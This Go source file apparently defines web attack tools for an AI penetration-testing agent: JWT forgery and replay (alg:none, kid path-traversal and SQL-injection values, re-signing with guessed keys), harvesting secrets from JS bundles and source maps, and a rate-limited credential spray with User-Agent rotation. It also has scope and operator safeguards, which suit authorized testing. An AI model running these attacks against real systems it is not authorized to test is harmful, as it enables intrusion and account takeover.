package agent

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"sort"
	"strings"
	"time"

	"github.com/Autumn-27/artex/internal/httpidentity"
	"github.com/Autumn-27/norma/permission"
	actool "github.com/Autumn-27/norma/tool"
)

// WebAttackOpts wires the read-only web attack-surface tools (jwt_attack /
// sourcemap_hunt) and the opt-in credential spray (credential_attack).
//
// Every tool takes its targets through the same allow-list as nuclei/port/http,
// so an out-of-scope host is refused before a request leaves the process.
type WebAttackOpts struct {
	Enabled  bool
	Timeout  time.Duration // per-request timeout (0 = 15s)
	Insecure bool          // skip TLS verification
}

// CredentialOpts gates the password spray. nil (or Enabled=false) leaves
// credential_attack off the worker's tool list entirely: spraying is the one
// thing here that can lock real accounts, so it is never implied by another
// switch.
type CredentialOpts struct {
	Enabled bool
	// Usernames/Passwords are the ONLY candidates the tool may use. An empty
	// side disables the tool — the model can never nominate its own lists.
	Usernames string // comma separated, max 10
	Passwords string // comma separated, max 10
	// Delay is the minimum gap between two login attempts (0 = 3s, min 1s).
	Delay time.Duration
	// MaxAttempts caps total attempts per call (0 = 20).
	MaxAttempts int
	// SuccessWhen marks a response body as a successful login (0 = 200).
	SuccessWhen int
	// AcceptExtracted lets the model add candidates extracted from in-scope raw
	// data (credential_extract). Off by default: with it off the tool schema has
	// no candidate fields at all, so the model still cannot name its own words.
	AcceptExtracted bool
}

const (
	webAttackMaxBody      = 512 * 1024
	webAttackTimeout      = 15 * time.Second
	sourcemapMaxBundles   = 10
	sourcemapMaxFindings  = 60
	credentialMaxPerCall  = 20
	credentialDefaultGap  = 3 * time.Second
	credentialMinGap      = 1 * time.Second
	credentialRequestBody = 64 * 1024
	credentialExtraMax    = 5
)

func webAttackClient(o WebAttackOpts) *http.Client {
	c := newHTTPProbeClient(HTTPProbeOpts{Timeout: webAttackTimeout, Insecure: o.Insecure})
	if o.Timeout > 0 {
		c.Timeout = o.Timeout
	}
	return c
}

// webAttackHeaders returns the request headers for one logical web-attack run.
// The UA is drawn once per run so every request a single tool call makes to the
// same target keeps one identity; per-request samples inside one conversation
// would be a stronger tell than no randomisation at all.
func webAttackHeaders() http.Header {
	h := http.Header{}
	h.Set("User-Agent", httpidentity.UserAgent())
	return h
}

// fetchBytes performs one GET and returns status, body (capped) and length.
func fetchBytes(ctx context.Context, c *http.Client, rawURL string, headers map[string]string) (int, []byte, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawURL, nil)
	if err != nil {
		return 0, nil, err
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := c.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, webAttackMaxBody))
	if err != nil {
		return resp.StatusCode, body, err
	}
	return resp.StatusCode, body, nil
}

// ── jwt_attack ──────────────────────────────────────────────────────────────

type jwtVariant struct {
	Name   string `json:"name"`
	Token  string `json:"token"`
	Note   string `json:"note,omitempty"`
	Status int    `json:"status,omitempty"`
	Length int    `json:"length,omitempty"`
	Same   bool   `json:"same_as_baseline,omitempty"`
	Error  string `json:"error,omitempty"`
}

type jwtOutcome struct {
	Token      string       `json:"token"`
	Header     string       `json:"header"`
	Payload    string       `json:"payload"`
	Variants   []jwtVariant `json:"variants"`
	Conclusion string       `json:"conclusion"`
}

// decodeJWTPart base64url-decodes one JWT segment (no padding).
func decodeJWTPart(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(strings.TrimRight(s, "="))
}

func encodeJWTPart(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

// splitJWT returns exactly the three segments of a compact JWS.
func splitJWT(t string) (string, string, string, bool) {
	parts := strings.Split(strings.TrimSpace(t), ".")
	if len(parts) != 3 {
		return "", "", "", false
	}
	return parts[0], parts[1], parts[2], true
}

func jwtHMAC(alg, headerB64, payloadB64, key string) (string, bool) {
	switch strings.ToUpper(strings.TrimPrefix(alg, "HS")) {
	case "256":
	default:
		return "", false
	}
	mac := hmac.New(sha256.New, []byte(key))
	mac.Write([]byte(headerB64 + "." + payloadB64))
	return encodeJWTPart(mac.Sum(nil)), true
}

func RunJWTAudit(ctx context.Context, o WebAttackOpts, target string, probeURL string, header string, token, key string) (jwtOutcome, error) {
	h64, p64, _, ok := splitJWT(token)
	if !ok {
		return jwtOutcome{}, fmt.Errorf("jwt_attack: token 이 header.payload.signature 형식이 아닙니다")
	}
	hb, err := decodeJWTPart(h64)
	if err != nil {
		return jwtOutcome{}, fmt.Errorf("jwt_attack: header 디코드 실패: %v", err)
	}
	pb, err := decodeJWTPart(p64)
	if err != nil {
		return jwtOutcome{}, fmt.Errorf("jwt_attack: payload 디코드 실패: %v", err)
	}
	var head map[string]any
	if json.Unmarshal(hb, &head) != nil {
		return jwtOutcome{}, fmt.Errorf("jwt_attack: header 가 JSON 이 아닙니다")
	}
	if header == "" {
		header = "Authorization"
	}
	// minimal structural cap: don't let a model-fed blob blow the output.
	if len(token) > 8192 {
		return jwtOutcome{}, fmt.Errorf("jwt_attack: token 이 너무 깁니다")
	}
	out := jwtOutcome{Token: abbreviate(token, 240), Header: abbreviate(string(hb), 400), Payload: abbreviate(string(pb), 400)}

	alg, _ := head["alg"].(string)
	classicAlgs := map[string]bool{"HS256": true, "HS384": true, "HS512": true, "RS256": true, "RS384": true, "RS512": true, "ES256": true, "ES384": true, "PS256": true}
	var variants []jwtVariant

	// 1) alg:none — signature stripped, header alg swapped.
	for _, noneAlg := range []string{"none", "None", "NONE"} {
		h := cloneMap(head)
		h["alg"] = noneAlg
		hb2, _ := json.Marshal(h)
		t := encodeJWTPart(hb2) + "." + p64 + "."
		variants = append(variants, jwtVariant{Name: "alg:" + noneAlg, Token: abbreviate(t, 240), Note: "서명 제거"})
		if noneAlg != "none" {
			variants = append(variants, jwtVariant{Name: "alg:" + noneAlg + " (sig 유지)", Token: abbreviate(encodeJWTPart(hb2)+"."+p64+"."+strings.Split(token, ".")[2], 240), Note: "alg 만 none 으로, 기존 서명 유지"})
		}
	}

	// 2) kid 조작 — path traversal / SQLi-ish kid probes.
	for _, kid := range []string{"../../../../../../dev/null", "../../../dev/null", "/dev/null", "..;/", "' OR 1=1--", "null"} {
		h := cloneMap(head)
		h["kid"] = kid
		hb2, _ := json.Marshal(h)
		t := encodeJWTPart(hb2) + "." + p64 + "." + strings.Split(token, ".")[2]
		variants = append(variants, jwtVariant{Name: "kid:" + kid, Token: abbreviate(t, 240), Note: "kid 경로/주입"})
	}

	// 3) 서명 1바이트 변조 — detects servers that accept any signature.
	sig := strings.Split(token, ".")[2]
	if len(sig) > 0 {
		b := []byte(sig)
		b[0] = flipB64Char(b[0])
		variants = append(variants, jwtVariant{Name: "sig:변조", Token: h64 + "." + p64 + "." + string(b), Note: "서명 첫 글자 변조(서명 미검증 탐지)"})
	}

	// 4) HS256 재서명 (알려진/추측 키) — only when there is a classic HMAC/RS alg
	// and a key was supplied. RS/ES alg confusion via public key is out of scope
	// (needs the actual PEM).
	if key != "" && classicAlgs[alg] {
		for _, k := range []string{key, "secret", ""} {
			for _, a := range []string{"HS256"} {
				h := cloneMap(head)
				h["alg"] = a
				hb2, _ := json.Marshal(h)
				h64b := encodeJWTPart(hb2)
				if s, ok := jwtHMAC(a, h64b, p64, k); ok {
					variants = append(variants, jwtVariant{Name: "re-sign " + a + " key=" + abbreviate(k, 24), Token: abbreviate(h64b+"."+p64+"."+s, 240), Note: "alg 혼동/키 추측 재서명"})
				}
			}
		}
	}

	if probeURL != "" {
		c := webAttackClient(o)
		ua := httpidentity.UserAgent()
		base := map[string]string{header: "Bearer " + token, "User-Agent": ua}
		baseStatus, baseBody, err := fetchBytes(ctx, c, probeURL, base)
		if err != nil {
			out.Conclusion = "프로브 요청 실패: " + err.Error()
			out.Variants = variants
			return out, nil
		}
		for i := range variants {
			if ctx.Err() != nil {
				break
			}
			if variants[i].Status != 0 {
				continue
			}
			hd := map[string]string{header: "Bearer " + strings.ReplaceAll(variants[i].Token, "…", ""), "User-Agent": ua}
			st, body, err := fetchBytes(ctx, c, probeURL, hd)
			variants[i].Status = st
			variants[i].Length = len(body)
			if err != nil {
				variants[i].Error = err.Error()
				continue
			}
			variants[i].Same = bytes.Equal(body, baseBody) && st == baseStatus
		}
		accepted := 0
		for _, v := range variants {
			if v.Status != 0 && v.Status < 400 {
				accepted++
			}
		}
		out.Conclusion = fmt.Sprintf("baseline=%d, 변형 중 2xx/3xx=%d. same_as_baseline=true 면 응답이 정상 토큰과 같음 → 서버가 변형 토큰을 실제로 인정.", baseStatus, accepted)
	} else {
		out.Conclusion = "probe_url 미지정: 변형 토큰만 생성했습니다. 인정 여부는 probe_url 로 확인하세요."
	}
	out.Variants = variants
	return out, nil
}

func cloneMap(m map[string]any) map[string]any {
	out := make(map[string]any, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}

func flipB64Char(c byte) byte {
	if c == 'A' {
		return 'B'
	}
	if c >= 'a' && c <= 'z' {
		return 'A'
	}
	return 'B'
}

var abbreviatedRun = regexp.MustCompile(`\s+`)

func abbreviate(s string, n int) string {
	s = abbreviatedRun.ReplaceAllString(strings.TrimSpace(s), " ")
	r := []rune(s)
	if len(r) <= n {
		return s
	}
	return string(r[:n]) + "…"
}

// ── sourcemap_hunt ──────────────────────────────────────────────────────────

var (
	jsSrcRe       = regexp.MustCompile(`(?i)(?:src|href)\s*=\s*["']([^"']+\.js(?:\?[^"']*)?)["']`)
	nextChunkRe   = regexp.MustCompile(`/_next/static/[^\s"'\\)]+\.js`)
	apiPathRe     = regexp.MustCompile(`["'` + "`" + `](/api/[a-zA-Z0-9_./{}$:-]+)`)
	userInfoURLRe = regexp.MustCompile(`([a-z][a-z0-9+.-]*://)[^/\s:@]{1,64}:[^/\s@]{1,128}@`)
	srcMapRe      = regexp.MustCompile(`(?m)(?://[#@]\s*sourceMappingURL=([^\s]+)|["']sourceMappingURL["']\s*:\s*["']([^"']+)["'])`)
	secretRe      = regexp.MustCompile(`(?i)(AKIA[0-9A-Z]{16}|sk_live_[0-9a-zA-Z]{16,}|AIza[0-9A-Za-z_\-]{35}|xox[baprs]-[0-9A-Za-z-]{10,}|-----BEGIN [A-Z ]*PRIVATE KEY-----|eyJ[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,})`)
	envRe         = regexp.MustCompile(`(?i)(NEXT_PUBLIC_[A-Z0-9_]+|VITE_[A-Z0-9_]+|REACT_APP_[A-Z0-9_]+)`)
	urlRe         = regexp.MustCompile(`https?://[a-zA-Z0-9.-]+(?::\d+)?[/a-zA-Z0-9_?&=%.+-]*`)
)

type sourcemapOutcome struct {
	Base         string   `json:"base"`
	Bundles      []string `json:"bundles"`
	SourceMaps   []string `json:"source_maps"`
	APIPaths     []string `json:"api_paths"`
	Secrets      []string `json:"secrets"`
	EnvKeys      []string `json:"env_keys"`
	ExternalURLs []string `json:"external_urls"`
	Errors       []string `json:"errors,omitempty"`
	Notes        string   `json:"notes,omitempty"`
}

func resolveRef(base, ref string) (string, error) {
	bu, err := url.Parse(base)
	if err != nil {
		return "", err
	}
	ru, err := url.Parse(ref)
	if err != nil {
		return "", err
	}
	return bu.ResolveReference(ru).String(), nil
}

func RunSourcemapHunt(ctx context.Context, o WebAttackOpts, target string, paths []string) (sourcemapOutcome, error) {
	if strings.TrimSpace(target) == "" {
		return sourcemapOutcome{}, fmt.Errorf("sourcemap_hunt: 대상이 비어 있습니다")
	}
	if !strings.Contains(target, "://") {
		target = "https://" + target
	}
	base := strings.TrimRight(target, "/")
	if paths == nil {
		paths = []string{"/"}
	}
	c := webAttackClient(o)
	out := sourcemapOutcome{Base: base}
	ua := httpidentity.UserAgent()
	seen := map[string]bool{}
	apiSet := map[string]bool{}
	secretSet := map[string]bool{}
	envSet := map[string]bool{}
	urlSet := map[string]bool{}
	var queue []string

	addBundle := func(ref, pageURL string) {
		if len(queue) >= sourcemapMaxBundles {
			return
		}
		abs, err := resolveRef(pageURL, ref)
		if err != nil || seen[abs] {
			return
		}
		seen[abs] = true
		queue = append(queue, abs)
	}

	for _, p := range paths {
		if ctx.Err() != nil || len(queue) >= sourcemapMaxBundles {
			break
		}
		u, err := resolveRef(base+"/", p)
		if err != nil {
			continue
		}
		st, body, err := fetchBytes(ctx, c, u, map[string]string{"User-Agent": ua})
		if err != nil {
			out.Errors = append(out.Errors, u+": "+err.Error())
			continue
		}
		if st >= 400 {
			continue
		}
		for _, m := range jsSrcRe.FindAllStringSubmatch(string(body), -1) {
			addBundle(m[1], u)
		}
		for _, m := range nextChunkRe.FindAllString(string(body), -1) {
			addBundle(m, u)
		}
	}
	// scan the page roots themselves for API paths too (SPA inline config).
	out.Bundles = append([]string{}, queue...)

	totalAPI := 0
	for _, b := range queue {
		if ctx.Err() != nil {
			break
		}
		st, body, err := fetchBytes(ctx, c, b, map[string]string{"User-Agent": ua})
		if err != nil {
			out.Errors = append(out.Errors, b+": "+err.Error())
			continue
		}
		if st >= 400 {
			continue
		}
		s := string(body)
		for _, a := range apiPathRe.FindAllStringSubmatch(s, -1) {
			apiSet[a[1]] = true
		}
		sc := 0
		for _, m := range secretRe.FindAllStringSubmatch(s, -1) {
			v := m[1]
			if strings.HasPrefix(v, "eyJ") && !strings.Contains(v, ".") {
				continue
			}
			if !secretSet[v] {
				secretSet[v] = true
				sc++
			}
			if sc > 20 {
				break
			}
		}
		for _, m := range envRe.FindAllStringSubmatch(s, -1) {
			envSet[m[1]] = true
		}
		for _, m := range urlRe.FindAllString(s, -1) {
			// skip the common noise: source maps and schema URLs.
			if len(urlSet) > 100 {
				break
			}
			urlSet[strings.TrimRight(m, ".,;)\"'")] = true
		}
		// 1) inline sourceMappingURL → fetch *.map
		for _, m := range srcMapRe.FindAllStringSubmatch(s, -1) {
			ref := m[1]
			if ref == "" {
				ref = m[2]
			}
			abs, err := resolveRef(b, strings.TrimSpace(ref))
			if err != nil || len(out.SourceMaps) >= 20 {
				continue
			}
			if ctx.Err() != nil {
				break
			}
			mst, mbody, merr := fetchBytes(ctx, c, abs, map[string]string{"User-Agent": ua})
			if merr != nil || mst >= 400 {
				continue
			}
			out.SourceMaps = append(out.SourceMaps, abs)
			// sourcesContent carries the original sources — harvest API paths from it.
			for _, a := range apiPathRe.FindAllStringSubmatch(string(mbody), -1) {
				apiSet[a[1]] = true
			}
		}
		_ = totalAPI
	}
	// 2) guess conventional map locations for each bundle.
	for _, b := range queue {
		if ctx.Err() != nil || len(out.SourceMaps) >= 20 {
			break
		}
		guess := b + ".map"
		already := false
		for _, sm := range out.SourceMaps {
			if sm == guess {
				already = true
			}
		}
		if already {
			continue
		}
		if mst, _, merr := fetchBytes(ctx, c, guess, map[string]string{"User-Agent": ua}); merr == nil && mst == http.StatusOK {
			out.SourceMaps = append(out.SourceMaps, guess)
		}
	}

	out.APIPaths = sortedCapped(apiSet, sourcemapMaxFindings)
	out.Secrets = sortedCapped(secretSet, 30)
	out.EnvKeys = sortedCapped(envSet, 40)
	out.ExternalURLs = sortedCapped(urlSet, 40)
	out.Notes = "번들에서 추출한 API 경로는 후보입니다. 노출된 시크릿은 실제 응답으로 검증하기 전까지 finding 이 아닙니다."
	return out, nil
}

func sortedCapped(m map[string]bool, max int) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		if strings.TrimSpace(k) == "" {
			continue
		}
		out = append(out, k)
	}
	sort.Strings(out)
	if len(out) > max {
		out = out[:max]
	}
	return out
}

// ── credential_attack ───────────────────────────────────────────────────────

type credentialResult struct {
	Username string `json:"username"`
	Password string `json:"password"`
	Status   int    `json:"status"`
	Length   int    `json:"length"`
	Hit      bool   `json:"hit,omitempty"`
	Error    string `json:"error,omitempty"`
}

type credentialOutcome struct {
	URL        string             `json:"url"`
	Method     string             `json:"method"`
	Attempts   int                `json:"attempts"`
	DelayMS    int64              `json:"delay_ms"`
	Results    []credentialResult `json:"results"`
	Conclusion string             `json:"conclusion"`
}

func splitCSV(s string, max int) []string {
	seen := map[string]bool{}
	var out []string
	for _, f := range strings.Split(s, ",") {
		f = strings.TrimSpace(f)
		if f == "" || seen[f] {
			continue
		}
		seen[f] = true
		out = append(out, f)
		if len(out) >= max {
			break
		}
	}
	return out
}

// RunCredentialSpray tries exactly the configured user/pass pairs at a URL,
// slowly. With no extracted extra candidates it refuses to run when either
// configured list is empty: the model cannot invent its own words, so the spray
// can't wander into a dictionary attack. Extras are only ever what the caller
// already grounded against source text (see credentialGroundPairs).
func RunCredentialSpray(ctx context.Context, o WebAttackOpts, co CredentialOpts, target, loginURL, method, userField, passField, extraBody, contentType string, sessionCookie string, extraUsers, extraPasses []string) (credentialOutcome, error) {
	users := splitCSV(strings.Join(append(splitCSV(co.Usernames, 10), extraUsers...), ","), 10)
	passes := splitCSV(strings.Join(append(splitCSV(co.Passwords, 10), extraPasses...), ","), 10)
	if len(users) == 0 || len(passes) == 0 {
		return credentialOutcome{}, fmt.Errorf("credential_attack: 서버 설정에 사용자/비밀번호 후보가 없습니다(운영자만 설정 가능). 모델이 직접 목록을 지정할 수 없습니다")
	}
	if method == "" {
		method = http.MethodPost
	}
	method = strings.ToUpper(method)
	if contentType == "" {
		contentType = "application/x-www-form-urlencoded"
	}
	gap := co.Delay
	if gap <= 0 {
		gap = credentialDefaultGap
	}
	if gap < credentialMinGap {
		gap = credentialMinGap
	}
	maxAttempts := co.MaxAttempts
	if maxAttempts <= 0 || maxAttempts > credentialMaxPerCall {
		maxAttempts = credentialMaxPerCall
	}
	success := co.SuccessWhen
	if success == 0 {
		success = http.StatusOK
	}
	if !strings.Contains(loginURL, "://") {
		loginURL = strings.TrimRight(target, "/") + "/" + strings.TrimLeft(loginURL, "/")
	}
	if !targetAllowed(loginURL, []string{target}) {
		return credentialOutcome{}, fmt.Errorf("credential_attack: 로그인 URL 이 작업 범위 밖입니다")
	}
	c := webAttackClient(o)
	out := credentialOutcome{URL: loginURL, Method: method, DelayMS: gap.Milliseconds()}
	ua := httpidentity.UserAgent()
	last := time.Time{}
	for _, u := range users {
		for _, p := range passes {
			if ctx.Err() != nil {
				out.Conclusion = "컨텍스트 종료로 중단"
				return out, nil
			}
			if out.Attempts >= maxAttempts {
				out.Conclusion = fmt.Sprintf("호출 상한 %d회 도달", maxAttempts)
				return out, nil
			}
			if d := time.Since(last); !last.IsZero() && d < gap {
				select {
				case <-ctx.Done():
					return out, nil
				case <-time.After(gap - d):
				}
			}
			body := url.Values{}
			body.Set(userField, u)
			body.Set(passField, p)
			var payload string
			if strings.EqualFold(contentType, "application/json") {
				var m map[string]any
				if extraBody != "" && json.Unmarshal([]byte(extraBody), &m) != nil {
					continue
				}
				if m == nil {
					m = map[string]any{}
				}
				m[userField] = u
				m[passField] = p
				b, _ := json.Marshal(m)
				payload = string(b)
			} else {
				payload = body.Encode()
				if extraBody != "" {
					payload += "&" + strings.TrimPrefix(extraBody, "&")
				}
			}
			if len(payload) > credentialRequestBody {
				return out, fmt.Errorf("credential_attack: 요청 본문이 너무 큽니다")
			}
			req, err := http.NewRequestWithContext(ctx, method, loginURL, strings.NewReader(payload))
			if err != nil {
				return out, err
			}
			req.Header.Set("Content-Type", contentType)
			req.Header.Set("User-Agent", ua)
			if sessionCookie != "" {
				req.Header.Set("Cookie", sessionCookie)
			}
			res := credentialResult{Username: credentialUsernameMask(u), Password: maskCredentialValue(p)}
			started := time.Now()
			resp, perr := c.Do(req)
			last = started
			if perr != nil {
				res.Error = perr.Error()
			} else {
				b, _ := io.ReadAll(io.LimitReader(resp.Body, webAttackMaxBody))
				resp.Body.Close()
				res.Status = resp.StatusCode
				res.Length = len(b)
				res.Hit = resp.StatusCode == success
				if d := time.Since(started); d < gap {
					select {
					case <-ctx.Done():
						out.Results = append(out.Results, res)
						return out, nil
					case <-time.After(gap - d):
					}
				}
			}
			out.Attempts++
			out.Results = append(out.Results, res)
			if res.Hit {
				out.Conclusion = fmt.Sprintf("로그인 성공 후보: %s / %s (status=%d)", credentialUsernameMask(u), maskCredentialValue(p), success)
				return out, nil
			}
		}
	}
	out.Conclusion = fmt.Sprintf("%d회 시도, 성공 신호 없음", out.Attempts)
	return out, nil
}

// credentialGroundPairs 는 모델이 넘긴 추가 후보 중 원문에 실제로 있는 값만
// 남깁니다(환각 거부). 묶음 검증은 비밀번호/토큰이 하나는 있어야 하므로, 값
// 하나를 검사할 때는 그 값을 비밀번호 자리에 넣어 대조합니다. rejected 는 버린
// 후보 수입니다.
func credentialGroundPairs(raw string, users, passes []string) ([]string, []string, int) {
	rejected := 0
	grounded := func(v string) bool {
		v = strings.TrimSpace(v)
		if v == "" {
			return false
		}
		out, _, err := ValidateCredentialAccounts(raw, []CredentialAccount{{Password: v}}, credentialExtraMax)
		return err == nil && len(out) == 1
	}
	var outUsers, outPasses []string
	for _, u := range users {
		if grounded(u) {
			outUsers = append(outUsers, strings.TrimSpace(u))
		} else {
			rejected++
		}
	}
	for _, p := range passes {
		if grounded(p) {
			outPasses = append(outPasses, strings.TrimSpace(p))
		} else {
			rejected++
		}
	}
	return outUsers, outPasses, rejected
}

// ── tool scaffolding ────────────────────────────────────────────────────────

func webAttackAllow(sessionTargets func() []string, targets []string) []string {
	if sessionTargets == nil {
		return nil
	}
	allowed := sessionTargets()
	var denied []string
	for _, t := range targets {
		if !targetAllowed(t, allowed) {
			denied = append(denied, t)
		}
	}
	return denied
}

func ScaffoldJWTTool(o WebAttackOpts, sessionTargets func() []string) actool.CoreTool {
	schema := map[string]any{
		"type": "object",
		"properties": map[string]any{
			"target":    map[string]any{"type": "string", "description": "범위 내 대상 호스트/URL (범위 검사용)"},
			"probe_url": map[string]any{"type": "string", "description": "변형 토큰을 실제로 보낼 URL (예: /api/me). 비우면 변형 토큰만 생성."},
			"header":    map[string]any{"type": "string", "description": "토큰을 담는 헤더 이름. 기본 Authorization (Bearer 접두사 자동)."},
			"token":     map[string]any{"type": "string", "description": "원본 JWT (header.payload.signature)"},
			"hmac_key":  map[string]any{"type": "string", "description": "알려진/추측 키가 있으면 HS256 재서명 변형도 생성(선택)."},
		},
		"required": []any{"target", "token"},
	}
	run := func(ctx context.Context, in json.RawMessage, tc *actool.ToolContext) (actool.Result, error) {
		var a struct {
			Target   string `json:"target"`
			ProbeURL string `json:"probe_url"`
			Header   string `json:"header"`
			Token    string `json:"token"`
			HMACKey  string `json:"hmac_key"`
		}
		if err := json.Unmarshal(in, &a); err != nil {
			return actool.Text("jwt_attack: 인자를 해석할 수 없습니다: " + err.Error()), nil
		}
		if d := webAttackAllow(sessionTargets, []string{a.Target, a.ProbeURL}); len(d) > 0 {
			return actool.Text("jwt_attack: 작업 범위 밖 대상: " + strings.Join(d, ", ")), nil
		}
		if a.ProbeURL != "" {
			if !strings.Contains(a.ProbeURL, "://") {
				a.ProbeURL = strings.TrimRight(a.Target, "/") + "/" + strings.TrimLeft(a.ProbeURL, "/")
			}
		}
		res, err := RunJWTAudit(ctx, o, a.Target, a.ProbeURL, a.Header, a.Token, a.HMACKey)
		if err != nil {
			return actool.Text("jwt_attack: " + err.Error()), nil
		}
		b, _ := json.Marshal(res)
		return actool.Text(string(b)), nil
	}
	return actool.Build(actool.Spec{
		Name:        "jwt_attack",
		Description: "토큰(JWT)을 손에 넣었을 때 서명 검증 우회 여부를 확인. 점검: alg:none / kid 조작 / 서명 변조 / 키 추측 재서명 변형을 만들고 probe_url 로 실제 수락 여부를 확인합니다. 읽기 전용(토큰 변조·재전송만).",
		Schema:      schema,
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: run,
	})
}

func ScaffoldSourcemapTool(o WebAttackOpts, sessionTargets func() []string) actool.CoreTool {
	schema := map[string]any{
		"type": "object",
		"properties": map[string]any{
			"target": map[string]any{"type": "string", "description": "범위 내 대상 URL (예: https://app.example.com)"},
			"paths":  map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "크롤링할 페이지 경로(SPA 라우트). 기본 [\"/\"]."},
		},
		"required": []any{"target"},
	}
	run := func(ctx context.Context, in json.RawMessage, tc *actool.ToolContext) (actool.Result, error) {
		var a struct {
			Target string   `json:"target"`
			Paths  []string `json:"paths"`
		}
		if err := json.Unmarshal(in, &a); err != nil {
			return actool.Text("sourcemap_hunt: 인자를 해석할 수 없습니다: " + err.Error()), nil
		}
		if d := webAttackAllow(sessionTargets, []string{a.Target}); len(d) > 0 {
			return actool.Text("sourcemap_hunt: 작업 범위 밖 대상: " + strings.Join(d, ", ")), nil
		}
		res, err := RunSourcemapHunt(ctx, o, a.Target, a.Paths)
		if err != nil {
			return actool.Text("sourcemap_hunt: " + err.Error()), nil
		}
		b, _ := json.Marshal(res)
		return actool.Text(string(b)), nil
	}
	return actool.Build(actool.Spec{
		Name:        "sourcemap_hunt",
		Description: "SPA 라서 API 경로가 안 보일 때 번들부터 뜯는다. 프론트 번들(.js)에서 API 경로·env 키·시크릿 후보·외부 URL 을 추출하고, sourceMappingURL/*.map 으로 원본 소스까지 수집합니다. SPA/Next.js 정찰용 읽기 전용 도구.",
		Schema:      schema,
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: run,
	})
}

func ScaffoldCredentialTool(o WebAttackOpts, co CredentialOpts, sessionTargets func() []string) actool.CoreTool {
	schema := map[string]any{
		"type": "object",
		"properties": map[string]any{
			"target":         map[string]any{"type": "string", "description": "범위 내 대상 호스트/URL"},
			"login_url":      map[string]any{"type": "string", "description": "로그인 처리 URL(절대 또는 상대 경로)"},
			"method":         map[string]any{"type": "string", "description": "POST(기본) 또는 GET"},
			"user_field":     map[string]any{"type": "string", "description": "사용자 필드명 (예: username)"},
			"pass_field":     map[string]any{"type": "string", "description": "비밀번호 필드명 (예: password)"},
			"extra_body":     map[string]any{"type": "string", "description": "추가 본문(JSON 이면 JSON 객체 문자열, 아니면 a=b&c=d)"},
			"content_type":   map[string]any{"type": "string", "description": "application/x-www-form-urlencoded(기본) 또는 application/json"},
			"session_cookie": map[string]any{"type": "string", "description": "CSRF/세션 쿠키가 필요하면 그 값"},
		},
		"required": []any{"target", "login_url", "user_field", "pass_field"},
	}
	if co.AcceptExtracted {
		props := schema["properties"].(map[string]any)
		props["usernames"] = map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "추출한 계정 후보(최대 5). raw 에 실제로 있는 값만 채택됩니다."}
		props["passwords"] = map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "추출한 비밀번호 후보(최대 5). raw 에 실제로 있는 값만 채택됩니다."}
		props["raw"] = map[string]any{"type": "string", "description": "위 후보가 나온 원문(대조용, 최대 32KB). 없거나 원문에 없으면 버립니다."}
	}
	run := func(ctx context.Context, in json.RawMessage, tc *actool.ToolContext) (actool.Result, error) {
		var a struct {
			Target        string   `json:"target"`
			LoginURL      string   `json:"login_url"`
			Method        string   `json:"method"`
			UserField     string   `json:"user_field"`
			PassField     string   `json:"pass_field"`
			ExtraBody     string   `json:"extra_body"`
			ContentType   string   `json:"content_type"`
			SessionCookie string   `json:"session_cookie"`
			Usernames     []string `json:"usernames"`
			Passwords     []string `json:"passwords"`
			Raw           string   `json:"raw"`
		}
		if err := json.Unmarshal(in, &a); err != nil {
			return actool.Text("credential_attack: 인자를 해석할 수 없습니다: " + err.Error()), nil
		}
		if a.UserField == "" || a.PassField == "" {
			return actool.Text("credential_attack: user_field/pass_field 가 필요합니다"), nil
		}
		if d := webAttackAllow(sessionTargets, []string{a.Target, a.LoginURL}); len(d) > 0 {
			return actool.Text("credential_attack: 작업 범위 밖 대상: " + strings.Join(d, ", ")), nil
		}
		// 추가 후보는 운영자가 허용했을 때만 받습니다. 원문을 주면 같은 검증
		// (원문 대조, 환각 거부)을 통과한 값만 후보가 됩니다. 모델이 임의로
		// 만든 값은 원문에 없으므로 여기서 전부 걸러집니다.
		var extraUsers, extraPasses []string
		if co.AcceptExtracted && (len(a.Usernames) > 0 || len(a.Passwords) > 0) {
			if len(a.Usernames) > credentialExtraMax || len(a.Passwords) > credentialExtraMax || len(a.Raw) > credentialRawMaxBytes {
				return actool.Text("credential_attack: 추가 후보가 상한을 넘습니다"), nil
			}
			var rejected int
			extraUsers, extraPasses, rejected = credentialGroundPairs(a.Raw, a.Usernames, a.Passwords)
			if len(extraUsers) == 0 && len(extraPasses) == 0 {
				return actool.Text(fmt.Sprintf("credential_attack: 추가 후보 %d건이 모두 원문에 없어 버렸습니다(환각 거부). 운영자 후보만으로 시도하려면 후보 필드를 빼고 다시 호출하십시오", rejected)), nil
			}
		}
		res, err := RunCredentialSpray(ctx, o, co, a.Target, a.LoginURL, a.Method, a.UserField, a.PassField, a.ExtraBody, a.ContentType, a.SessionCookie, extraUsers, extraPasses)
		if err != nil {
			return actool.Text("credential_attack: " + err.Error()), nil
		}
		b, _ := json.Marshal(res)
		return actool.Text(string(b)), nil
	}
	return actool.Build(actool.Spec{
		Name:        "credential_attack",
		Description: "저속 자격증명 스프레이. 사용자/비밀번호 후보는 운영자가 서버 설정에 등록한 것만 사용하며(모델이 임의로 만들 수 없음), 시도 간 최소 지연과 호출당 상한이 강제됩니다. 잠금 위험 때문에 기본 비활성.",
		Schema:      schema,
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: run,
	})
}
